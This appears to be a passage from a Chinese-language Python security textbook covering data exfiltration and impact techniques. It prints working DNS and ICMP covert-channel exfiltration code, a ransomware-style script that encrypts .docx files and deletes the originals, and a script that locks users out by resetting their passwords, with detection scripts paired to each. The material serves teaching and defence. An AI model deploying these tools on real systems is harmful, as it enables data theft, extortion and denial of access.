    ip = IP(src=query[IP].dst, dst=query[IP].src)
    dns = DNS(
        id=query[DNS].id,
        qr=1,
        qdcount=1,
        ancount=1,
        qd=query[DNS].qd,
        an=answer)
    if query.haslayer(UDP):
        udp = UDP(dport=query[UDP].sport, sport=port)
        response = ip / udp / dns
    elif query.haslayer(TCP):
        tcp = TCP(dport=query[TCP].sport, sport=port)
        response = ip / tcp / dns
    else:
        return
    send(response, verbose=0)

extracted = ""

def extractData(x):
    global extracted
    if x.haslayer(DNS) and not x.haslayer(ICMP):
        if x.haslayer(UDP):
            if not x[UDP].dport == port:
                return
        elif x.haslayer(TCP):
            if not x[TCP].dport == port:
                return
        domain = x[DNS].qd.qname
        ind = domain.index(bytes(".", "utf-8"))
        data = domain[:ind]
        padnum = (4 - (len(data) % 4)) % 4
        data += bytes("=" * padnum, "utf-8")
        try:
            decoded = b64decode(data).decode("utf-8")
            print("Received: %s" % decoded)
            if decoded == "R":
                sendResponse(x, "10.0.0.2")
                print("End transmission")
                print(extracted)
                extracted = ""
            else:
                extracted += decoded
                sendResponse(x, "10.0.0.1")
        except Exception as e:
            print(e)
            sendResponse(x, "10.0.0.0")

sniff(prn=extractData)
```

代码示例`DNSExfiltrationServer.py`旨在实现这些目标。它使用`scapy`的`sniff`函数监听流量，并将其发送到`extractData`函数进行处理。

服务器当前配置为监听端口13337，因此`extractData`会检查嗅探到的流量是否是发送到该端口的DNS请求。如果是，它会读取主机名，提取编码的数据，并尝试解码。

在处理数据时，服务器会查找以下三种情况之一：

- **消息数据：** 任何不是字母*R*的Base64编码数据都被视为正在窃取的数据的一部分。服务器通过将响应中的IP地址设置为`10.0.0.1`来确认收到此数据。
- **结束传输：** 客户端用字母*R*表示传输结束。服务器以IP地址`10.0.0.2`确认此操作。
- **无效数据：** 如果数据解码不正确，这可能表明客户端请求格式错误，或者请求来自执行窃取的恶意软件以外的其他人。在这种情况下，服务器以`10.0.0.0`响应，这可以向客户端指示错误或将其他用户重定向到不同的站点。

确定所需的IP地址后，服务器使用`scapy`构建一个适当的DNS响应数据包以匹配收到的请求，并将其发送回客户端。

## 运行代码

本示例中的客户端和服务器代码必须在不同的系统上运行，因为`scapy`的`sniff`功能无法在环回适配器上工作。客户端代码中的IP地址应更改为服务器的地址。

更新IP地址后，首先运行服务器代码，使其绑定套接字并监听来自客户端的数据。然后，启动客户端代码以产生以下输出：

```
>python DNSExfiltrationClient.py
Transmitting This is data
b'VGhpcyBpcyBkYXRh'
Received successfully
Transmitting  being exfil
b'IGJlaW5nIGV4Zmls'
Received successfully
Transmitting trated over
b'dHJhdGVkIG92ZXIg'
Received successfully
Transmitting DNS
b'RE5T'
Received successfully
Transmitting R
b'Ug=='
Acknowledged end transmission
```

此输出由五组三行组成。每一行都说明客户端正在传输一块数据，打印编码后的数据，然后打印服务器对该消息的响应。

客户端可能不会显示每行发送的确认（甚至可能不显示任何行的发送）。这是因为`scapy`在计算机网络栈之外工作，不绑定任何套接字。这意味着示例中的端口13337是关闭的，导致服务器在`scapy`能够发送适当的响应之前就回复了ICMP端口不可达数据包。在Linux中，可以使用以下`iptables`命令禁用这些数据包：`iptables -I OUTPUT -p icmp --icmp-type destination-unreachable -j DROP`。

服务器应产生以下输出：

```
$ sudo python DNSExfiltrationServer.py
Received: This is data
Received:  being exfil
Received: trated over
Received: DNS
Received: R
End transmission
This is data being exfiltrated over DNS
```

此输出打印接收到的每一行数据、何时接收到传输结束消息（R）以及从客户端接收到的完整消息。

## 检测替代协议

上一个示例使用DNS进行数据渗出，因为这是一个相对常见的选择。基于DNS的渗出对防御者的一个优势是，主机名字段是DNS请求中放置数据的唯一逻辑位置，这使其相对容易检测。

### DetectAlternativeProtocol.py

```python
from scapy.all import *
from base64 import b64decode
from pandas import Series
from scipy.stats import entropy

def calcEntropy(data):
    s = Series(data)
    counts = s.value_counts()
    return entropy(counts)

threshold = 100
def testData(d):
    if calcEntropy(d) > threshold:
        return "encrypted"
    try:
        decoded = b64decode(d)
        return decoded
    except:
        return False

def processPacket(p):
    if p.haslayer(IP):
        src = p[IP].src
        dst = p[IP].dst
    else:
        return

    if p.haslayer(DNS):
        hostname = p[DNS].qd.qname.decode("utf-8")
        d = hostname.split(".")
        for v in d:
            res = testData(v)
            if res == "encrypted":
                print("Potential encrypted data in DNS packet %s->%s" %
                      (src,dst))
            elif res:
                print("Extracted data %s from DNS packet %s->%s" %
                      (res,src,dst))

sniff(prn=processPacket)
```

代码示例`DetectAlternativeProtocol.py`旨在分析DNS请求或响应中的主机名，以寻找潜在数据渗出的迹象。它通过计算主机名中包含的数据的熵以及它是否可能包含Base64编码的数据来实现这一点。

## 检测嵌入数据

上一节中的`DNSExfiltrationServer`代码监控DNS流量并从中提取主机名信息。它与此代码的主要区别在于，服务器代码知道在何处查找渗出的数据以及数据的格式。

在不了解底层格式或数据的情况下识别渗出的数据可能很困难。对于未混淆的数据，可以使用字符串匹配搜索某些关键字。对于混淆的数据，检测数据渗出的一种方法是寻找混淆的迹象，例如以下内容：

- **编码：** 编码算法（如Base64和URL编码）创建具有某些特征的输出，Python脚本可以搜索这些特征。例如，Base64编码将限于特定字符集，并且（如果未去除填充）长度始终是四个字符的倍数。
- **熵：** 熵是衡量数据随机性的指标。正常的主机名具有相对较低的熵，因为它们是单词。另一方面，加密数据将具有更高的熵，因为它更具随机性。

上一个代码示例实现了这两种混淆搜索。它将主机名分解为其组成部分，并搜索每个部分的高熵或Base64解码能力。如果一块数据触发了其中任何一项检查，它就会被打印出来。

## 运行代码

与之前一样，DNS渗出客户端和服务器代码应在不同的机器上运行，而`DetectAlternativeProtocol`脚本可以在任一机器上运行。运行这三个脚本（最后启动客户端）应产生类似于以下内容的输出：

```
>python DetectAlternativeProtocol.py
Extracted data b'This is data' from DNS packet 192.168.50.209->3.220.15.000
Extracted data b'This is data' from DNS packet 3.220.15.000->192.168.50.209
Extracted data b' being exfil' from DNS packet 192.168.50.209->3.220.15.000
Extracted data b' being exfil' from DNS packet 3.220.15.000->192.168.50.209
Extracted data b'trated over ' from DNS packet 192.168.50.209->3.220.15.000
Extracted data b'trated over ' from DNS packet 3.220.15.000->192.168.50.209
Extracted data b'DNS' from DNS packet 192.168.50.209->3.220.15.000
Extracted data b'DNS' from DNS packet 3.220.15.000->192.168.50.209
```

如图所示，`DetectAlternativeProtocol`代码识别了通过DNS传输的每一块数据，除了最后表示传输结束的R。每条数据被看到两次的原因是DNS响应包含它正在回答的查询，因此编码数据出现在两个数据包中。

## 非应用层协议

OSI模型通常用作可视化网络栈的工具。OSI模型定义了七层：

- 应用层
- 表示层
- 会话层
- 传输层
- 网络层
- 数据链路层
- 物理层

虽然OSI模型并不完全对应于数据包的层次，但某些协议（如TCP、UDP、HTTP等）主要在特定层运行。通常，大多数数据传输发生在OSI模型的应用层（第7层），因为这是它设计支持的。

然而，情况并非必须如此。较低层的协议（如TCP、UDP、ICMP等）具有承载数据的能力。在某些情况下，这是它们的主要功能，就像TCP和UDP数据包封装其他协议一样。

非应用层协议承载数据的能力可以被利用来进行数据渗出。通过将数据嵌入这些较低层的协议中，可能能够规避专注于OSI模型较高层的防御。

## 通过非应用层协议进行数据渗出

一些低层协议（如TCP和UDP）被设计为承载数据。其他协议（如ICMP）则不是。ICMP被设计为错误消息协议，而不是数据传输协议。这并不意味着ICMP不能承载数据。ICMP数据包可以有可用于数据渗出的有效负载。然而，由于大多数ICMP数据包中的有效负载是异常的，它们可能更容易被发现。

[图12.2](https://example.com)显示了Wireshark中的一个示例ICMP数据包。

![图12.2：ICMP数据包](img/9ee6ebb7ef7c03336437471946d072b1_232_0.png)

ICMP数据包中的`type`和`code`字段旨在说明其目的并携带错误信息。例如，ICMP类型3代码3数据包表示数据包尝试联系的目标端口不可达。

ICMP数据包中的`code`字段可以包含一个字节。这可以用作数据渗出的极低带宽通道。

## 非应用层客户端

与上一个示例不同，此数据渗出代码是单向的。客户端向服务器发送数据，但不会收到返回的确认。因此，数据丢失、数据包乱序等的概率更高。

### NonApplicationClient.py

from scapy.all import *

def transmit(message, host):
    for m in message:
        packet = IP(dst=host)/ICMP(code = ord(m))
        send(packet)

host = ""
message = "Hello"
transmit(message,host)

代码示例 `NonApplicationClient.py` 实现了一个使用 ICMP `code` 字段的数据外泄客户端。借助 `scapy`，构建相应的数据包非常容易，因为所有其他字段值都会自动生成。

## 非应用层服务器

连接的服务端也相当简单。它的角色是读取每个 ICMP 数据包中包含的 `code` 值，并将其打印到终端。

## NonApplicationServer.py

```
from scapy.all import *

def printData(x):
    d = chr(x[ICMP].code)
    print(d,end="",flush=True)

sniff(filter="icmp", prn=printData)
```

代码示例 `NonApplicationServer.py` 演示了这一点。使用 `scapy` 的 `sniff` 函数，可以通过设置过滤器为 `icmp` 来监控 ICMP 数据包的流量。匹配的数据包会提取 `code` 字段的值，使用 `chr` 转换为字符并打印到终端。

调用 `print` 命令时，使用了 `end` 和 `flush` 参数。将 `end` 设置为 `""` 告诉 `print` 不要在语句末尾包含换行符，将 `flush` 设置为 `True` 指示 `print` 立即打印输出而不进行缓冲。

## 运行代码

与前面的示例一样，客户端和服务端代码设计为在不同的系统上运行。在客户端更新 `ip` 的值后，先运行服务端代码，然后运行客户端代码。

客户端代码应产生以下输出：

```
>python NonApplicationClient.py
.
Sent 1 packets.
.
Sent 1 packets.
.
Sent 1 packets.
.
Sent 1 packets.
.
Sent 1 packets.
```

在 `transmit` 中调用 `send` 时，未包含 `verbose` 参数，因此使用其默认值。结果，客户端代码会记录它发送的每个数据包（`Hello` 中的每个字母对应一个数据包）。

服务端代码应显示以下结果：

```
> sudo python NonApplicationServer.py
HHeelllloo
```

请注意，消息 `Hello` 中的每个字母在服务端的输出中都重复了。图 12.3 显示了运行代码时的 Wireshark 流量捕获。

| 序号 | 时间 | 源地址 | 目的地址 | 协议 | 长度 | 源端口 | 目的端口 | 信息 |
|---|---|---|---|---|---|---|---|---|
| 10 | 1.903079 | 192.1... | 3.220... | ICMP | 42 | | | Echo (ping) request id=0x0000, seq=0/0, ttl=64 (reply in 15) |
| 11 | 1.907347 | 192.1... | 3.220... | ICMP | 42 | | | Echo (ping) request id=0x0000, seq=0/0, ttl=64 (reply in 19) |
| 12 | 1.909987 | 192.1... | 3.220... | ICMP | 42 | | | Echo (ping) request id=0x0000, seq=0/0, ttl=64 (no response found!) |
| 13 | 1.912873 | 192.1... | 3.220... | ICMP | 42 | | | Echo (ping) request id=0x0000, seq=0/0, ttl=64 (reply in 23) |
| 14 | 1.915326 | 192.1... | 3.220... | ICMP | 42 | | | Echo (ping) request id=0x0000, seq=0/0, ttl=64 (reply in 25) |
| 15 | 1.928866 | 3.220... | 192.1... | ICMP | 42 | | | Echo (ping) reply id=0x0000, seq=0/0, ttl=48 (request in 10) |
| 19 | 1.936139 | 3.220... | 192.1... | ICMP | 42 | | | Echo (ping) reply id=0x0000, seq=0/0, ttl=48 (request in 11) |
| 23 | 1.940598 | 3.220... | 192.1... | ICMP | 42 | | | Echo (ping) reply id=0x0000, seq=0/0, ttl=48 (request in 13) |
| 24 | 1.940598 | 3.220... | 192.1... | ICMP | 42 | | | Echo (ping) reply id=0x0000, seq=0/0, ttl=48 |
| 25 | 1.940941 | 3.220... | 192.1... | ICMP | 42 | | | Echo (ping) reply id=0x0000, seq=0/0, ttl=48 (request in 14) |

**图 12.3：** 非应用层服务器输出

图片显示了来自客户端的请求和来自服务器的回复，尽管服务器代码并未发送任何回复。原因是 `scapy` 的默认类型值为 8，即 ping 请求。

当服务器收到 ping 请求时，它会回复该 ping。在嗅探流量时，服务器会看到请求和回复，并从两者中提取 `code` 字段，从而导致重复。

## 检测非应用层数据外泄

上一节的代码创建了一个带宽非常低的数据外泄通道。通过此通道发送任何数量的数据都会产生大量的 ICMP 数据包，这可能足以引起更深入的调查。

鉴于 ICMP 数据包非常简单，其中没有太多地方可以隐藏数据。这使得在没有任何先验知识的情况下，检测基于 ICMP 的数据外泄通道成为可能。

## DetectNonApplicationProtocol.py

```
from scapy.all import *

# Based on
# https://www.iana.org/assignments/icmp-parameters/icmp-parameters.xhtml
typecode = {
    0: [0],
    3: [x for x in range(16)],
    5: [x for x in range(4)],
    8: [0],
    9: [0,16],
    10: [0],
    11: [0,1],
    12: [0,1,2],
    13: [0],
    14: [0],
    40: [x for x in range(6)],
    41: [],
    42: [0],
    43: [x for x in range(5)],
    253: [],
    254: []
}
def testICMP(p):
    t = p[ICMP].type
    c = p[ICMP].code
    if t in typecode:
        if not c in typecode[t]:
            print("Anomalous code detected %x/%s" % (t,chr(t)))
    else:
        print("Anomalous type detected %x/%s" % (t,chr(t)))

def processPacket(p):
    if p.haslayer(ICMP):
        testICMP(p)

sniff(prn=processPacket)
```

除非数据嵌入在 ICMP 有效载荷中，否则它很可能位于 `type` 和/或 `code` 字段中。代码示例 `DetectNonApplicationProtocol.py` 检查这些字段是否存在异常数据。

## 识别异常的类型和代码值

ICMP 的 `type` 和 `code` 字段各包含一个字节，因此它们各自可以容纳 256 个可能的值。然而，这些值中的绝大多数都不是合法的。

有效的类型编号通常小于 14，尽管一些较大的值用于实验目的。所有其他类型值都是保留的、已弃用的或未分配的。

有效的代码值限制更为严格。代码值被分配给特定的类型，并且大多数类型只允许代码为 0。具有非零代码的七种类型中，除类型 3（有 16 个）外，其他都少于六个有效代码。

对类型和代码值的限制使得很容易确定 `type` 和 `code` 字段是否被用于数据外泄。代码中的 `typecode` 字典存储了有效的组合。如果检测到具有无效类型或代码的 ICMP 数据包，则会以十六进制和字符形式打印该值。

## 运行代码

`DetectNonApplicationProtocol` 脚本可以在客户端、服务器或网卡设置为监控模式的系统上运行。运行代码应产生以下输出：

```
>python DetectNonApplicationProtocol.py
Anomalous code detected 48/H
Anomalous code detected 65/e
Anomalous code detected 6c/l
Anomalous code detected 6c/l
Anomalous code detected 6f/o
Anomalous code detected 48/H
Anomalous code detected 65/e
Anomalous code detected 6c/l
Anomalous code detected 6c/l
Anomalous code detected 6f/o
```

与服务器一样，此代码会看到 ICMP 请求和回复数据包。结果，正在传输的整个消息在客户端的请求和服务端的回复中都重复了。

## 总结

在本章中，我们探讨了如何使用 Python 来支持数据外泄。第一个代码示例演示了如何使用非标准协议（如 DNS）进行数据外泄以及如何检测它。

本章的其余部分探讨了使用非应用层协议进行数据外泄。使用 Python，实现了一个基于 ICMP 的低带宽数据外泄通道，并根据其使用非标准类型和代码值进行了检测。

## 建议练习

- 1. 编辑 DNS 外泄代码，允许通过使用响应中的 IP 地址来确认特定数据包，从而实现数据包的并行发送、乱序发送或重发。
- 2. 调整 `DetectAlternativeProtocol` 中的熵阈值以识别加密数据。
- 3. 实现通过不同的非应用层协议（如 TCP 或 UDP）进行数据外泄。
- 4. 修改 `NonApplicationServer.py` 以消除因同时读取 ping 请求和响应而导致的字母重复。
- 5. 扩展 `DetectNonApplicationProtocol` 以检测上一个练习中的数据外泄。

# 第13章
实现影响

某些网络攻击活动永远不会达到这一阶段。如果攻击的目标是获取敏感且有价值的数据，那么上一章讨论的数据窃取技术就可以让攻击者实现其目标。

然而，某些攻击旨在以某种方式对目标环境造成损害。这正是MITRE ATT&CK框架中“影响”战术的重点，如[图13.1](#)所示。

![](img/9ee6ebb7ef7c03336437471946d072b1_239_0.png)

**图13.1：** MITRE ATT&CK：影响

攻击者可以通过多种不同的方式实现影响。本章将探讨“为影响而加密数据”和“账户访问移除”这两种技术。

### 为影响而加密数据

现代加密算法的设计目标是能够抵御所有已知且当前可行的攻击。任何没有相应解密密钥的人都无法读取加密数据。

虽然这对数据隐私有利，但它也可能被试图对目标造成损害的攻击者所利用。只有拥有正确解密密钥的人才能读取加密数据。如果用户的数据被攻击者使用只有攻击者知道的密钥加密，那么用户在没有备份的情况下将无法再访问自己的数据。

### 为影响而加密数据

恶意软件通过几种不同的方式利用数据加密来造成影响。它们之间的主要区别在于如何处理解密密钥：

- **勒索软件：** 勒索软件旨在利用数据加密为攻击者牟利。解密密钥由攻击者保存，并出售回给数据所有者。
- **数据擦除器：** 加密数据在破坏数据方面，其效果可能与试图完全擦除驱动器一样有效。恶意软件擦除器，例如NotPetya (https://us-cert.cisa.gov/ncas/alerts/TA17-181A)，可能会加密数据然后丢弃密钥。

从底层来看，这两种恶意软件在很大程度上是相同的。勒索软件版本包含了保存密钥和解密数据的功能，而数据擦除器可能缺乏这些功能。

DataEncryption.py

```python
from pathlib import Path
from Crypto.Cipher import AES
import os

key = b"Sixteen byte key"
iv = os.urandom(16)
def encrypt(data):
    cipher = AES.new(key,AES.MODE_CBC,iv)
    return cipher.encrypt(data)

def decrypt(data):
    cipher = AES.new(key,AES.MODE_CBC,iv)
    return cipher.decrypt(data)

def encryptFile(path):
    with open(str(path),"rb") as f:
        data = f.read()
    with open(str(path)+".encrypted","wb") as f:
        f.write(encrypt(data))
    os.remove(str(path))

def decryptFile(filename):
    with open(filename+".encrypted","rb") as f:
        data = f.read()
    with open(filename,"wb") as f:
        f.write(decrypt(data))
    os.remove(filename+".encrypted")
def getFiles(directory,ext):
    paths = list(Path(directory).rglob("*"+ext))
    return paths

directory = os.path.join(os.getcwd(),"Documents")
ext = ".docx"
paths = getFiles(directory,ext)
for path in paths:
    encryptFile(path)

while(True):
    print("Enter decryption code: ")
    code = input().rstrip()
    if code == "Decrypt files":
        paths = getFiles(directory,".docx.encrypted")
        for path in paths:
            filename = str(path).rstrip(".encrypted")
            decryptFile(path)
        break
```

代码示例`DataEncryption.py`实现了为影响而加密数据。它识别特定文件进行加密，加密它们，并请求解密代码来解密它们。

### 识别要加密的文件

大多数勒索软件变种被设计为仅加密特定类型的文件。这样做的原因是，加密错误的文件可能会导致计算机无法使用。专注于可能包含有价值数据的特定类型文件，可以在不冒损坏受感染计算机风险的情况下达到相同的效果。

`DataEncryption`代码示例仅关注特定目录中的Microsoft Word（`.docx`）文件。使用`Path`的`rglob`函数，可以构建一个匹配所需条件的文件名列表。然后，代码可以遍历此列表进行加密和解密。

### 加密和解密文件

`DataEncryption`脚本的大部分内容用于数据加密和解密。这可以分为两个阶段：文件操作和数据加密。

与大多数勒索软件一样，`DataEncryption`会为其加密的文件附加一个新的扩展名。在本例中，这是通过一个三步过程实现的：

1. 从旧文件中读取要加密的数据。
2. 将加密数据写入新文件。
3. 删除旧文件。

Python的文件操作负责步骤1和3，而调用`os.system`则用于删除旧文件。

`DataEncryption`中的实际加密代码可能看起来很熟悉，因为它也出现在我们对用于命令与控制的加密通道的探索中。在那次探索中，我们将数据分成块进行单独加密和处理，但加密和解密函数也可以一次接受并处理整个明文/密文。

## 运行代码

`DataEncryption`脚本旨在加密同一目录下`Documents`文件夹中的`.docx`文件。运行代码会产生以下输出：

```
>python DataEncryption.py
Enter decryption code:
```

运行代码后，查看`Documents`**目录**中包含的文件。该目录应包含一个名为`Resume.docx.encrypted`**的文件，其中包含乱码**。

此时，程序会提示输入解密代码。这类似于勒索软件的操作方式，在支付赎金后提供解密密钥。

该程序的密码是`Decrypt files`。在提示符下输入此密码后，再次查看`Documents`目录中的文件。原始的`Resume.docx`应该被恢复并可读。

### 检测文件加密

利用数据加密造成影响的恶意软件（即勒索软件和数据擦除器）的行为与正常程序不同。这些恶意软件的一些定义特征包括：

- **数据加密：** 勒索软件和数据擦除器都旨在通过加密使数据无法访问。文件加密过程可用于检测勒索软件或数据擦除器恶意软件。
- **文件访问：** 勒索软件和数据擦除器需要读写文件作为加密过程的一部分。加密整个文件系统需要访问许多文件。

这些操作可用于在勒索软件通知被打开之前，检测系统中是否存在数据加密恶意软件。然而，要有效地做到这一点，需要对系统进行深度访问或实时轮询。

例如，可以通过监控加密库的使用或持续监控进程的打开文件句柄来检测勒索软件。钩住API可能很复杂，除非文件非常大，否则捕获我们示例代码的打开文件句柄的可能性很小，因为它只在需要时才打开句柄。

CheckFileEntropies.py

```python
from pandas import Series
from scipy.stats import entropy
from pathlib import Path

def calcEntropy(data):
    s = Series(data)
    counts = s.value_counts()
    return entropy(counts)

def calcFileEntropy(filename):
    with open(filename,"rb") as f:
        b = list(f.read())
    fileLen = len(b)
    e = calcEntropy(b)
    return e

def getFiles(directory,ext):
    paths = list(Path(directory).rglob("*"+ext+"*"))
    return paths

threshold = 0
def checkFiles(directory,ext):
    files = getFiles(directory,ext)
    for f in files:
        entropy = calcFileEntropy(f)
        if entropy> threshold:
            print("%s is potentially encrypted (entropy %f)" %
                  (f,entropy))

directory = "Documents"
ext = ".docx"
checkFiles(directory,ext)
```

代码示例`CheckFileEntropies.py`采用启发式方法来检测系统中是否存在数据加密恶意软件。执行时，它会计算目录中文件的熵值，将这些值与阈值（当前设置为0）进行比较，并在超过阈值时进行报告。

## 查找感兴趣的文件

在上一节中，我们讨论了勒索软件为何只加密特定类型的文件以保持系统稳定性。示例代码会查找具有特定扩展名的文件，然后对其进行加密。

理想情况下，我们也希望只检查感兴趣的文件，但在这里查找`.docx`文件是行不通的。我们的示例代码（与大多数勒索软件一样）会在其加密的文件后附加一个新的扩展名。加密后的文件`Resume.docx.encrypted`在搜索`.docx`扩展名的文件时不会出现。

此代码示例中的`findFiles`函数已针对此情况进行了修改。代码会查找文件名中包含字符串`.docx`的文件，但该字符串前后可以有可变的文本。这将匹配`Resume.docx.encrypted`，而无需我们知道勒索软件会为其加密的文件添加`.encrypted`扩展名。

这个正则表达式可能会导致一些误报，但这不像对文件加密代码那么重要。意外计算几个额外文件的熵不会破坏系统。

## 计算文件熵

识别出符合我们标准的文件后，我们需要计算它们的熵。`checkEntropy`函数在之前的代码示例中已经出现过，但我们需要将文件转换为它可以处理的字节列表。

使用参数`"rb"`调用文件的`open`函数，会告诉它将文件解释为二进制文件而不是文本文件。将其转换为列表后，我们就可以将一个变量传递给`Series`。`Series`内置的值计数函数会统计每个字节值的出现次数，然后`scipy.stats`就可以计算熵了。

## 运行代码

`CheckFileEntropies`提供了文件熵的快照。为了进行比较，尝试在运行`DataEncryption.py`之前和之后分别运行它。

在未加密状态下运行`Resume.docx`的代码应产生以下输出：

```
>python CheckFileEntropies.py
Documents\Resume.docx is potentially encrypted (entropy 4.955858)
```

现在，在另一个终端窗口中，运行`DataEncryption`。在不输入密码（这会解密文件）的情况下，再次运行`CheckFileEntropies`，产生以下结果：

```
>python CheckFileEntropies.py
Documents\Resume.docx.encrypted is potentially encrypted (entropy 5.534059)
```

请注意，由于加密，文件的熵增加了。Microsoft Office文件本身具有相对较高的熵，因为它们包含大量非文本内容。此外，简历中的实际文本相当短。尽管如此，加密前后的熵变化仍然很明显。

这个`CheckFileEntropies`脚本有几个局限性，例如它只在加密后提供检测，容易产生误报，并且无法识别相关的恶意进程。然而，它确实提供了一个快速检查，可以帮助识别加密文件。

## 账户访问移除

Windows和Linux操作系统都建立在以账户为中心的模型上。用户、应用程序、文件等都被分配到一个特定的账户，并拥有一组相关的权限。

在这种模型下，访问账户对于使用计算机的能力至关重要。移除对用户账户的访问权限可能对个人或企业产生重大影响。

## 移除用户账户访问权限

可以通过几种不同的方式移除用户账户的访问权限，其持久性程度各不相同。在一个极端情况下，可以完全删除一个用户账户及其所有关联的文件、程序等。虽然如果攻击的最终目标是破坏或中断，这是一个选项，但它没有提供利用账户访问权限进行勒索或将攻击货币化的机会。

更改账户密码是一个更简单且可能更快的替代方案。如果没有账户拥有必要的权限（管理员/超级用户）将密码改回，那么更改后的密码可以产生与删除账户相同的效果，但提供了在需要时撤销更改的选项。

## AccountAccessRemoval.py

```python
import os,platform

def setWindowsPassword(username,password):
    from win32com import adsi
    ads_obj = adsi.ADsGetObject("WinNT://localhost/%s,user"%username)
    ads_obj.GetInfo()
    ads_obj.SetPassword(password)

def setLinuxPassword(username,password):
    os.system('echo %s:%s | chpasswd' % (username,password))

def changeCriteria(username):
    if username in ["testuser","user1"]:
        return True
    else:
        return False

if platform.system() == "Windows":
    import wmi
    w = wmi.WMI()
    for user in w.Win32_UserAccount():
        username = user.Name
        if changeCriteria(username):
            print("Changing password: %s"%username)
            setWindowsPassword(username,"newpass")
else:
    import pwd
    for p in pwd.getpwall():
        if p.pw_uid == 0 or p.pw_uid > 1000:
            username = p.pw_name
            if changeCriteria(username):
                print("Changing password: %s"%username)
                setLinuxPassword(username,"newpass")
```

代码示例`AccountAccessRemoval.py`采用了这种方法来移除账户访问权限。在Windows和Linux操作系统上，具有特权（管理员/超级用户）的攻击者都可以更改指定账户的密码。

## 更改Windows密码

在Windows上，Windows管理规范（WMI）提供了遍历系统上用户账户列表的能力。在Python中，这可以通过使用`wmi.WMI`的实例调用`Win32_UserAccount`函数来实现。

主函数从每个账户对象中提取用户名，并将其发送到`changeCriteria`函数进行评估。在这种情况下，用户名为`testuser`或`user1`的用户账户将被更改密码。

实际的密码更改使用`win32com.adsi`进行。这代表Active Directory服务接口（ADSI）组件对象模型（COM）接口。ADSI用于在网络级别管理目录服务，包括用户管理。

命令`adsi.ADsGetObject("WinNT://localhost/%s,user"%username)`将返回指定用户账户的对象。此对象包含一个`SetPassword`函数，允许管理员设置指定账户的密码。

## 更改Linux密码

Linux版本的代码旨在使用Linux的内置功能实现相同的功能。它不使用WMI来枚举用户账户，而是使用Python的`pwd`库。

`pwd`模块允许访问Unix用户账户和密码数据库。其`getpwall`函数允许遍历系统上的所有账户。

在Linux中，root用户的用户ID为0，所有用户账户的用户ID都大于1000。如果一个账户的用户ID符合这些标准，其名称将被发送到`changeCriteria`。

具有指定名称的账户将被发送到`setLinuxPassword`，该函数使用`os.system`调用`chpasswd`实用程序。此实用程序期望用户输入`username:password`来更改用户名账户的密码。此信息通过将echo的结果通过管道传递给`chpasswd`来发送。

## 运行代码

更改用户密码需要提升的权限。此代码必须在Windows中的管理员命令提示符下运行，或在Linux中使用超级用户权限运行。

如果系统上存在名为`testuser`的账户，在Windows中运行代码应产生类似以下的结果：

```
>python AccountAccessRemoval.py
Changing password: testuser
```

如图所示，程序成功更改了用户的密码，因为管理员账户可以更改任何账户密码。

在具有超级用户权限和`testuser`账户的Linux系统上运行代码会产生几乎相同的输出，如下所示：

```
> sudo python AccountAccessRemoval.py
Changing password: testuser
```

如果系统上没有其他管理员级别的账户，更改用户密码可以是拒绝账户访问的有效方法。如果系统启用了启动保护和磁盘加密，这可能会永久拒绝用户访问其文件，或者直到为新密码提出赎金要求。

## 检测账户访问移除

上一节中的代码示例通过更改密码来拒绝账户访问。监控密码更改有助于检测这一点；但是，由于合法的密码更改，它也可能产生误报。

## DetectPasswordChange.py

import datetime, platform, subprocess

def QueryEventLog(eventID):
    server = "localhost"
    logtype = "Security"
    flags = win32evtlog.EVENTLOG_FORWARDS_READ | win32evtlog.EVENTLOG_SEQUENTIAL_READ
    logs = []
    h = win32evtlog.OpenEventLog(server, logtype)
    while True:
        events = win32evtlog.ReadEventLog(h, flags, 0)
        if events:
            for event in events:
                if event.EventID == eventID:
                    logs.append(event)
        else:
            break
    return logs

def checkWindowsPasswordChange():
    events = QueryEventLog(4724)
    for event in events:
        changed = event.StringInserts[0]
        changer = event.StringInserts[4]
        time = event.TimeGenerated
        print("Password of %s changed by %s at %s" % (changed, changer, time))

def compareDates(date1, date2):
    x = [int(x) for x in date1.split("/")]
    d1 = datetime.datetime(x[2], x[0], x[1])
    x = [int(x) for x in date2.split("/")]
    d2 = datetime.datetime(x[2], x[0], x[1])
    return d2 >= d1

threshold = "01/01/2021"
def checkLinuxPasswordChange():
    import pwd, grp
    for p in pwd.getpwall():
        user = p[0]
        results = subprocess.check_output(["passwd", user, "-S"]).decode("utf-8")
        date = results.split(" ")[2]
        if compareDates(threshold, date):
            print("Password of %s changed on %s" % (user, date))

if platform.system() == "Windows":
    import win32evtlog
    checkWindowsPasswordChange()
else:
    checkLinuxPasswordChange()

`DetectPasswordChange.py` 代码示例使用了 Windows 和 Linux 的内置功能来检测每个系统上的密码更改。

## 在 Windows 中检测密码更改

在 Windows 中，密码更改是由 Windows 事件日志记录的事件。其事件 ID 为 4724，一个示例事件如 [图 13.2](Figure 13.2) 所示。

[图 13.2](Figure 13.2) 显示 Windows 事件被分为 `Subject`（主体）和 `Target`（目标）账户。`Subject` 执行了密码更改，而 `Target` 是密码被更改的账户。

`QueryEventLog` 函数与之前的代码示例相同。在这种情况下，传递事件 ID 4724 会产生包含三条有用信息的结果：

- **已更改：** 密码被修改的账户的用户名（`StringInserts[0]`）
- **更改者：** 执行更改的账户的用户名（`StringInserts[4]`）
- **时间：** 密码更改发生的时间（`TimeGenerated`）

![](img/9ee6ebb7ef7c03336437471946d072b1_253_0.png)

**图 13.2：** 密码更改事件

`checkWindowsPasswordChange` **函数**从日志中提取这些数据并将结果打印到控制台。

## 在 Linux 中检测密码更改

`checkLinuxPasswordChange` 采用了不同的方法来识别更改的密码。与 `AccountAccessRemoval` **代码**一样，它使用 `pwd` 模块遍历每个用户账户。

使用 `-s` 标志调用 Linux 的 `passwd` 工具将打印出当前账户的状态信息。结果有七个字段，其中第一个是用户名，第三个是上次密码更改的日期。

每个用户账户都会有一个“上次更改”日期，因此代码使用一个阈值来确定密码更改是否值得关注。在这种情况下，阈值设置为 2021 年 1 月 1 日。

`compareDates` 函数使用 Python 的 `datetime` 模块来确定密码的上次更改日期是否在阈值日期之后。使用 `split`，每个格式为 `MM/DD/YYYY` 的日期被分割成一个列表 `(month, day, year)`。然后将这些值输入到 `datetime` 对象中，这些对象可以通过数学比较运算符（>、< 等）用于比较日期。如果密码的更改日期比阈值日期更近，则将此信息打印到终端。

## 运行代码

与上一节一样，运行此代码需要提升的权限。在 Windows 中，这需要访问安全日志，而安全日志只能在管理员命令提示符下访问。以管理员身份运行代码会产生以下输出：

```
>python DetectPasswordChange.py
Password of testuser changed by hepos at 2021-09-30 09:18:25
```

